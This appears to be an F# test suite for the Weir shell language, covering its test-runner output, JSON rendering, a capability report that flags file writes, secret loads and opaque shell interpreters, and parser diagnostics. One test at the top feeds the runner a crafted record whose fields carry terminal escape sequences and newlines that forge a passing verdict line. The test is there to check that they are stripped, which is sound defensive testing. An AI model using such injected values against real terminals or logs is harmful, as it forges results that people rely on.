                Name = "x\nok    tests/b.weir  forged\u001b[2J"
                Ok = false
                Message = "boom\u001b]0;title\u0007\rFAIL"
                File = "t.weir\n0 failed"
                Line = 1
                Col = 1
                Ms = -1L
            }

            let lines =
                Weir.TestRunner.render opts false id 60000L { run [ hostile ] 0 with Output = "" }

            Expect.equal lines.Length 3 "a newline in a name or a place adds no line"

            for l in lines do
                Expect.isFalse
                    (l.Contains '\u001b' || l.Contains '\r' || l.Contains '\u0007')
                    $"no control byte survives: {l}"

            Expect.stringStarts lines[0] "FAIL  tests/a.weir  x" "the verdict line is the runner's"
        }
        test "--json: a line per case, or one for the file" {
            Expect.equal
                (Weir.TestRunner.renderJson (run [ case "adds" true ] 0))
                [ "{\"file\":\"tests/a.weir\",\"name\":\"adds\",\"ok\":true,\"ms\":2}" ]
                "a case"

            Expect.equal
                (Weir.TestRunner.renderJson (run [] 3))
                [
                    "{\"file\":\"tests/a.weir\",\"ok\":false,\"message\":\"exited 3\",\"ms\":12,\"output\":\"said this\\n\",\"stdout\":\"said this\\n\"}"
                ]
                "a failing file with its output, and the stream it came on"

            // a file that stopped says why: the first block of its stderr [D:test-only-none]
            let stopped = {
                run [] 1 with
                    Output = "a.weir:1:5: type error [unbound]:\nprnt 1\n\nlater\n"
                    Stdout = ""
                    Stderr = "a.weir:1:5: type error [unbound]:\nprnt 1\n\nlater\n"
            }

            match Weir.TestRunner.renderJson stopped with
            | [ line ] ->
                Expect.stringContains
                    line
                    "\"message\":\"exited 1: a.weir:1:5: type error [unbound]:\\nprnt 1\""
                    "the reason is the block up to the first blank line"

                Expect.stringContains line "\"stderr\":\"a.weir:1:5" "stderr on its own"
                Expect.isFalse (line.Contains "\"stdout\"") "an empty stream is left out"
            | other -> failtest $"one line for the file: {other}"

            match Weir.TestRunner.parseArgs [ "--only"; "x"; "--pass-with-no-tests" ] with
            | Ok o -> Expect.isTrue o.PassWithNoTests "the opt-out parses"
            | Error e -> failtest e
        }
    ]

// the JSON builder writes what the writer calls it stands for write
// [D:json-builder]
let hunt5Tests =
    let caps (lines: string list) : string =
        let _, pairs, _, _, _ = Weir.Analyze.analyzeLines "hunt5.weir" lines

        Weir.Can.collect "hunt5.weir" (Weir.Can.ofChecked pairs)
        |> Weir.Can.renderHuman "hunt5.weir"

    testList "hunt 5 findings" [
        test "--can reports the file the redirect writes [D:can-report] [D:into-file]" {
            let out =
                caps [
                    "printf \"x\" > \"/x/out.txt\""
                    "printf \"y\" >> \"/x/log.txt\""
                    "printf \"z\" | tr a b > \"/x/chain.txt\""
                    "let p = \"/x/q\""
                    "printf \"w\" > $p"
                ]

            for needle in
                [
                    "> /x/out.txt  hunt5.weir:1:12"
                    ">> /x/log.txt  hunt5.weir:2:12"
                    "> /x/chain.txt"
                    "> (path not statically known)  hunt5.weir:5:12"
                ] do
                Expect.stringContains out needle "the sink is a write"
        }
        test "--can reports a Secret an adapter or an operand loads [D:can-secret-load]" {
            let cfg = "type Cfg = { host: string; token: Secret; backup: Option<Secret> }"

            for adapter in [ "json"; "yaml"; "toml" ] do
                let out = caps [ cfg; $"let c = [\"x\"] |> from {adapter} Cfg"; "print c.host" ]

                Expect.stringContains out $"loads token (from {adapter} Cfg)  hunt5.weir:2:" adapter
                Expect.stringContains out $"loads backup (from {adapter} Cfg)" $"{adapter}: an optional one"
                Expect.isFalse (out.Contains "loads host") $"{adapter}: a field that is no Secret"

            let nested =
                caps [
                    "type Key = { id: string; value: Secret }"
                    "type Ring = { name: string; keys: seq<Key> }"
                    "let r = [\"x\"] |> from json Ring"
                    "print r.name"
                ]

            Expect.stringContains nested "loads value (from json Key)" "a record the document holds"

            let rows =
                caps [
                    "type Row = { name: string; key: Secret }"
                    "let rows = [\"name,key\"] |> from csv Row"
                    "print $\"{rows |> Seq.length}\""
                ]

            Expect.stringContains rows "loads key (from csv Row)" "a csv column"

            let operand =
                caps [
                    "type Cli = { [<Positional>] keys: seq<Secret> }"
                    "let cli = Args.load Cli"
                    "print $\"{cli.keys |> Seq.length}\""
                ]

            Expect.stringContains operand "loads keys (Args.load Cli)" "the operand's words"

            let plain =
                caps [
                    "type P = { host: string }"
                    "let p = [\"x\"] |> from json P"
                    "print p.host"
                ]

            Expect.isFalse (plain.Contains "secrets") "no Secret, no entry"
        }
        test "--can reports what an init file's directives do [D:can-init-directives]" {
            let lines = [
                "#init"
                "#session {"
                "    cwd = \"/srv\""
                "    env = [ \"EDITOR\", \"hx\" ]"
                "}"
                "#alias k = kubectl"
                "#alias run = sh -c"
                "#alias up = cd .."
            ]

            let found = Weir.Can.initCaps "init.weir" lines
            let out = Weir.Can.renderHuman "init.weir" found
            Expect.stringContains out "kubectl  init.weir:6:1" "an alias names the program its name runs"
            Expect.stringContains out "sh (opaque)  init.weir:7:1" "an interpreter is opaque, as in a script"
            Expect.equal (Weir.Can.opaqueCount found) 1 "so --strict refuses the file"
            Expect.stringContains out "changes the working directory (#alias)  init.weir:8:1" "an alias of cd"
            Expect.stringContains out "changes the working directory (#session cwd)  init.weir:3:5" "the session's cwd"
            Expect.stringContains out "sets EDITOR for children (#session env)  init.weir:4:5" "and its env, by name"
            Expect.isEmpty (Weir.Can.initCaps "s.weir" [ "print \"x\"" ]) "a script has no directives"
        }
        test
            "--can sees an interpreter named by its path, and exit or fail used as a value [D:can-opaque-path] [D:can-report]" {
            skipOnWindows ()
            let out = caps [ "/bin/sh -c \"echo hi\""; "[\"x\"] |> Seq.iter fail" ]
            Expect.stringContains out "/bin/sh (opaque)" "a path names the same interpreter"
            Expect.stringContains out "1 opaque site(s)" "and the report says it is incomplete"
            Expect.stringContains out "terminates:" "fail handed to Seq.iter still ends the script"
            Expect.stringContains out "fail  hunt5.weir:2:" "at the line that names it"

            let direct = caps [ "if 1 == 2 then exit 3"; "print \"x\"" ]
            Expect.equal (direct.Split("exit  hunt5.weir").Length - 1) 1 $"an applied exit is still one site: {direct}"
        }
        test "a JSON document at a terminal is still JSON [D:json-tty-escape]" {
            let doc = "{\"a\":\"x\u0085y\u009bz\u202E\"}"
            let shown = Weir.Types.sanitizeTtyJson doc

            Expect.equal
                shown
                "{\"a\":\"x\\u0085y\\u009Bz\\u202E\"}"
                "a control is written as the escape JSON has for it"

            use parsed = System.Text.Json.JsonDocument.Parse shown

            Expect.equal
                (parsed.RootElement.GetProperty("a").GetString())
                "x\u0085y\u009bz\u202E"
                "and the document reads back as the text it held"

            Expect.equal (Weir.Types.sanitizeTtyData "x\u0085") "x\\x85" "a message keeps the form a message shows"

            Expect.equal
                (runLive "{| a = \"x\\u{85}y\" |} |> to json |> Str.join \"\"")
                (VStr "{\"a\":\"x\u0085y\"}")
                "and what goes to a pipe or a file is the text itself"
        }
        test "--can keeps a member's fact when it is piped or applied [D:can-report]" {
            let out =
                caps [
                    "within proc srv = sleep 5"
                    "    srv |> Proc.stop"
                    "within proc w = sleep 5"
                    "    let _c = Proc.wait w"
                    "    ()"
                    "let _all = Env.vars"
                    "let _body = Http.get \"https://example.test/x\" |> Http.expect"
                ]

            for needle in
                [
                    "Proc.stop  hunt5.weir:2:"
                    "Proc.wait  hunt5.weir:4:"
                    "the entire environment (Env.vars)"
                    "https://example.test/x"
                ] do
                Expect.stringContains out needle "the member is reported"
        }
        test "--can reads a reader's path from its own slot [D:file-reader-order]" {
            let out =
                caps [
                    "let a = File.readBytesAt 0B 1B \"/x/a\""
                    "let b = File.readFrom 0B \"/x/b\""
                    "let c = \"/x/c\" |> File.readFrom 0B"
                    "let d = [\"/x/d\"] |> Seq.map (File.readBytesAt 0B 1B)"
                    "print $\"{Bytes.length a} {b.next} {c.next} {Seq.length d}\""
                ]

            for needle in
                [
                    "File.readBytesAt /x/a"
                    "File.readFrom /x/b"
                    "File.readFrom /x/c"
                    "File.readBytesAt (path not statically known)"
                ] do
                Expect.stringContains out needle "the path is read where the member takes it"

            Expect.isFalse
                (out.Contains "File.readFrom (path not statically known)")
                "a literal in the path slot is named"
        }
    ]

let jsonBuilderTests =
    let render (n: Weir.Json.Node) : string =
        use ms = new System.IO.MemoryStream()

        (use w = new System.Text.Json.Utf8JsonWriter(ms)
         n w)

        System.Text.Encoding.UTF8.GetString(ms.ToArray())

    testList "the JSON builder [D:json-builder]" [
        test "fields are bare pairs in source order, by the value's type" {
            let n =
                Weir.Json.jobj {
                    "s", "a"
                    "i", 3
                    "l", 5L
                    "b", true
                    "none", (None: string option)
                    "some", Some "x"
                }

            Expect.equal (render n) """{"s":"a","i":3,"l":5,"b":true,"none":null,"some":"x"}""" ""
        }
        test "a nested object, lists as arrays, and a field left out" {
            let pos (l: int) (c: int) =
                Weir.Json.jobj {
                    "line", l
                    "character", c
                }

            let code = ""

            let n =
                Weir.Json.jobj {
                    "range",
                    Weir.Json.jobj {
                        "start", pos 1 2
                        "end", pos 1 5
                    }

                    if code <> "" then
                        "code", code

                    "detail", Weir.Json.orOmit None
                    "shown", Weir.Json.orOmit (Some "d")
                    "tags", [ "a"; "b" ]
                    "mixed", [ Weir.Json.str "a"; Weir.Json.num 1; Weir.Json.bool false; Weir.Json.nil ]
                    "none", ([]: string list)
                }

            Expect.equal
                (render n)
                """{"range":{"start":{"line":1,"character":2},"end":{"line":1,"character":5}},"shown":"d","tags":["a","b"],"mixed":["a",1,false,null],"none":[]}"""
                ""
        }
        test "a loop yields a field per item, and jfields splices into an object" {
            let extra =
                Weir.Json.jfields {
                    "x", 1
                    "y", 2
                }

            let n =
                Weir.Json.jobj {
                    for k in [ "a"; "b" ] do
                        k, k.ToUpperInvariant()

                    yield! extra

                    "items", [ for i in 1..2 -> Weir.Json.jobj { "n", i } ]

                    "lazy", Weir.Json.arr (seq { for i in 1..2 -> Weir.Json.num i })
                }

            Expect.equal (render n) """{"a":"A","b":"B","x":1,"y":2,"items":[{"n":1},{"n":2}],"lazy":[1,2]}""" ""
        }
        test "the getters default on an absent or wrong-typed property" {
            use doc =
                System.Text.Json.JsonDocument.Parse """{"s":"v","n":4,"b":false,"xs":["a",1,"b"],"bad":[1]}"""

            let r = doc.RootElement
            Expect.equal (Weir.Json.strOr "d" "s" r) "v" ""
            Expect.equal (Weir.Json.strOr "d" "n" r) "d" "a number is no string"
            Expect.equal (Weir.Json.intOr 9 "n" r) 4 ""
            Expect.equal (Weir.Json.intOr 9 "absent" r) 9 ""
            Expect.equal (Weir.Json.boolOr true "b" r) false ""
            Expect.equal (Weir.Json.boolOr true "s" r) true "a string is no bool"
            Expect.equal (Weir.Json.strListOr [ "z" ] "xs" r) [ "a"; "b" ] "the string elements"
            Expect.equal (Weir.Json.strListOr [ "z" ] "s" r) [ "z" ] ""
            Expect.isSome (Weir.Json.tryProp "bad" r) ""
            Expect.isNone (Weir.Json.tryProp "absent" r) ""
        }
    ]

let hunt5CheckerTests =
    testList "hunt 5 findings (checker and eval)" [
        test "`| into` is refused with the redirect's spelling, after a value head and in a block (H5-A4)" {
            mustSayIn
                "a4.weir"
                [ "let xs = [\"a\"]"; "xs | into \"f\"" ]
                "'| into' is written with '>' in weir: `cmd > out.txt` replaces the file"
                "a value head gets the retirement message"

            mustSayIn
                "a4b.weir"
                [ "let p = \"o.txt\""; "if 1 == 1 then"; "    printf \"x\" | into $p" ]
                "'| into' is written with '>' in weir: `cmd > out.txt` replaces the file"
                "the block-level splice gets the retirement message"

            errorsCleanIn
                "a4c.weir"
                [ "let p = \"o.txt\""; "if 1 == 1 then"; "    printf \"x\" > $p" ]
                "the block-level redirect to a spliced path checks clean"
        }
        test "a compound loop-head value is told to parenthesize (H5-B2)" {
            mustSayIn
                "b2.weir"
                [
                    "let n = repeat interval=10ms from count = 1 + 1"
                    "    count + 1"
                    "until c"
                    "    c >= 3"
                    "print $\"{n}\""
                ]
                "the state's first value is an atom — parenthesize the compound"
                "from"

            mustSayIn
                "b2b.weir"
                [ "retry attempts=3 interval=1ms * 2"; "    true" ]
                "'interval='s value is an atom — parenthesize the compound"
                "a key value"
        }
        test "an argv word starting with `in` parses in a block let (H5-E2) [D:block-let-cmd]" {
            errorsCleanIn
                "e2.weir"
                [ "within cd \"/tmp\""; "    let _y = echo in-scope | line"; "    print \"x\"" ]
                "in-scope is argv, not the let-in keyword"

            errorsCleanIn
                "e2b.weir"
                [ "if 1 == 1 then"; "    let _z = echo in.txt | line"; "    print \"y\"" ]
                "in.txt too"
        }
        test "a bareword `in` is an argv word on a command line in every block position [D:argv-in]" {
            for name, lines in
                [
                    "if", [ "if 1 == 1 then"; "    echo building in release mode" ]
                    "within", [ "within cd \"/tmp\""; "    echo building in release mode" ]
                    "arm", [ "match 1 with"; "| 1 -> echo arm in match"; "| _ -> echo other" ]
                    "lambda", [ "[\"a\"] |> Seq.iter (fun x -> echo lambda $x in body)" ]
                    "for", [ "for x in [\"p\"] do"; "    echo for $x in loop" ]
                    "fn", [ "let f () ="; "    echo building in release mode"; "f () |> Seq.iter print" ]
                    "fn-let",
                    [
                        "let report dir ="
                        "    let n = 3"
                        "    echo found $n files in $dir"
                        "report \"src\" |> Seq.iter print"
                    ]
                    "let-rhs", [ "let xs ="; "    echo a in b"; "xs |> Seq.iter print" ]
                    "piped", [ "if 1 == 1 then"; "    [\"v\"] | echo piped in block" ]
                    "let-in", [ "let r = (let w = echo single in w)"; "r |> Seq.iter print" ]
                ] do
                errorsCleanIn $"in-{name}.weir" lines $"`in` is argv: {name}"
        }
        test "a cd statement is legal in every block position [D:cd-block-statement]" {
            for name, lines in
                [
                    "if-else", [ "if 1 == 1 then"; "    cd \"/\""; "    print pwd"; "else"; "    cd \"/tmp\"" ]
                    "if-tail", [ "if 1 == 1 then"; "    print \"x\""; "    cd \"/\"" ]
                    "one-line-if", [ "if 1 == 1 then cd \"/\"" ]
                    "for", [ "for d in [\"/\"] do"; "    cd d"; "    print pwd" ]
                    "for-only", [ "for d in [\"/\"] do"; "    cd $d" ]
                    "pfor", [ "pfor d in [\"/\"] do"; "    cd d"; "    print d" ]
                    "fn", [ "let f () ="; "    cd \"/\""; "    print pwd"; "f ()" ]
                    "lambda", [ "[\"/\"] |> Seq.iter (fun d -> cd d)" ]
                    "lambda-block", [ "[\"/\"] |> Seq.iter (fun d ->"; "    cd d"; "    print d)" ]
                    "within", [ "within cd \"/tmp\""; "    cd \"/\""; "    print pwd" ]
                    "arm", [ "match 1 with"; "| 1 -> cd \"/\""; "| _ -> print \"no\"" ]
                    "value", [ "let d = cd \"/\""; "print d" ]
                    "fn-value", [ "let g () ="; "    cd \"/\""; "print (g ())" ]
                ] do
                errorsCleanIn $"cd-{name}.weir" lines $"cd is a statement: {name}"
        }
        test "a head only a program can be named is a command whether or not it is installed [D:program-only-head]" {
            for name, line, prog in
                [
                    "dotted", "no-such-tool3.99 --version", "no-such-tool3.99"
                    "plus", "nosuchtool++ --version", "nosuchtool++"
                    "forced", "^nosuchtool++ -c x", "nosuchtool++"
                    "alone", "no-such-tool3.99", "no-such-tool3.99"
                ] do
                let diags = diagsIn $"po-{name}.weir" [ line ]

                Expect.isEmpty
                    (diags |> List.filter (fun d -> d.Severity = "error"))
                    $"{name}: no error — {diags |> List.map _.Message}"

                Expect.isTrue
                    (diags
                     |> List.exists (fun d ->
                         d.Severity = "warning"
                         && d.Message.Contains $"command not found on PATH: {prog}"))
                    $"{name}: cmd-not-found warns — {diags |> List.map _.Message}"

            mustSayIn
                "po-block.weir"
                [ "if 1 == 1 then"; "    no-such-tool3.99 --version" ]
                "command not found on PATH: no-such-tool3.99"
                "in a block too"

            // a head that is an expression stays one
            errorsCleanIn "po-float.weir" [ "let x = 1.5"; "let y = 3.5 + x"; "print $\"{y}\"" ] "a float"

            errorsCleanIn
                "po-field.weir"
                [ "let x = {| y = fun n -> n + 1 |}"; "let v = x.y 2"; "print $\"{v}\"" ]
                "a bound name's field"

            errorsCleanIn "po-range.weir" [ "let lo = 1"; "let r = [lo..5]"; "print $\"{r}\"" ] "a range"

            mustSayIn
                "po-unbound.weir"
                [ "let n = usr.name"; "print n" ]
                "unbound variable 'usr'"
                "a mistyped record stays an error"
        }
        test "a start failure blames a working directory that is gone or closed [D:cwd-start-failure]" {
            let gone = tempPath "weir-cwd-gone"

            match Weir.Proc.cwdRefusal gone with
            | Some m -> Expect.stringContains m $"the working directory no longer exists: {gone}" "a vanished directory"
            | None -> failtest "a vanished directory must be refused"

            withTempDir "weir-cwd-ok" (fun d -> Expect.isNone (Weir.Proc.cwdRefusal d) "a usable directory")

            if
                not (System.OperatingSystem.IsWindows())
                && System.Environment.UserName <> "root"
            then
                withTempDir "weir-cwd-closed" (fun d ->
                    let closed = Path.Combine(d, "nox")
                    Directory.CreateDirectory closed |> ignore
                    File.SetUnixFileMode(closed, UnixFileMode.UserRead ||| UnixFileMode.UserWrite)

                    try
                        match Weir.Proc.cwdRefusal closed with
                        | Some m ->
                            Expect.stringContains m "cannot be entered (permission denied)" "no search permission"
                        | None -> failtest "a directory with no search permission must be refused"
                    finally
                        File.SetUnixFileMode(
                            closed,
                            UnixFileMode.UserRead ||| UnixFileMode.UserWrite ||| UnixFileMode.UserExecute
                        ))
        }
        test "a bare cd statement is an expression, never a streamed command (H5-X1) [D:cd-silent-statement]" {
            let _, stmts, _, _, _ =
                Weir.Analyze.analyzeLines "x1.weir" [ "cd /tmp"; "print \"after\"" ]

            match stmts with
            | (_, first) :: _ ->
                match first.Kind with
                | Weir.Statements.KExpr _ -> ()
                | other -> failtest $"cd classified as {other.GetType().Name}, not KExpr"
            | [] -> failtest "no statements"
        }
        test "File.readFrom reads a /proc file whose size is 0 (H5-A3) [D:file-readbytesat]" {
            if System.IO.File.Exists "/proc/self/status" then
                match run "File.readFrom 0B \"/proc/self/status\"" with
                | VRecord(_, fields) ->
                    match fields |> List.tryFind (fun (k, _) -> k = "lines") with
                    | Some(_, VSeq lines) -> Expect.isNonEmpty (List.ofSeq lines) "the lines are there"
                    | other -> failtest $"no lines field: {other}"
                | v -> failtest $"not a record: {v}"
        }
    ]
